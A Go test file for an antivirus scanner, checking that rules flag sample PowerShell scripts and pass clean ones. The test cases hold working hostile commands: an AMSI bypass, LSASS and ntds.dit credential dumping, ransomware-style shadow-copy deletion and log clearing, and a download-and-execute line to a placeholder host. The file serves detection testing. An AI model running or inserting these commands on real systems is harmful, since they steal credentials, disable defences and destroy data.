package av

import "testing"

func TestV41ModernScriptDetectors(t *testing.T) {
	cases := []struct {
		name string
		rule string
		body string
	}{
		{"amsi.ps1", "POWERSHELL_AMSI_BYPASS", "$a='amsiInitFailed'; $t=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $t.GetField($a,$null).SetValue($null,$true)"},
		{"lsass.ps1", "CREDENTIAL_ACCESS_LSASS", "procdump.exe -ma lsass.exe C:\\temp\\lsass.dmp"},
		{"ntds.ps1", "CREDENTIAL_ACCESS_NTDS", "vssadmin create shadow /for=C: ; esentutl /y C:\\Windows\\NTDS\\ntds.dit"},
		{"ransom.ps1", "RANSOMWARE_BEHAVIOR", "vssadmin delete shadows /all /quiet; wevtutil cl System; icacls C:\\Users /grant everyone:F; rename *.doc *.locked"},
		{"dl.ps1", "SCRIPT_DOWNLOAD_EXEC", "IWR http://example.invalid/a.exe -OutFile a.exe; Start-Process a.exe"},
	}
	for _, tc := range cases {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		if !hasFinding(r, tc.rule, tc.name, "") {
			t.Fatalf("%s: missing %s, findings=%+v state=%s", tc.name, tc.rule, r.Findings, r.State)
		}
	}
}

func TestV41CleanScriptNoFalsePositives(t *testing.T) {
	for _, body := range []string{
		"Write-Host 'hello world'; Get-ChildItem C:\\Users; $name='test'",
		"# documentation about amsi and lsass architecture\nWrite-Output done",
	} {
		r := avScanBytes(t, "clean.ps1", []byte(body), nil)
		if r.State != "clear" || len(r.Findings) != 0 {
			t.Fatalf("clean.ps1 FP: state=%s findings=%+v", r.State, r.Findings)
		}
	}
}
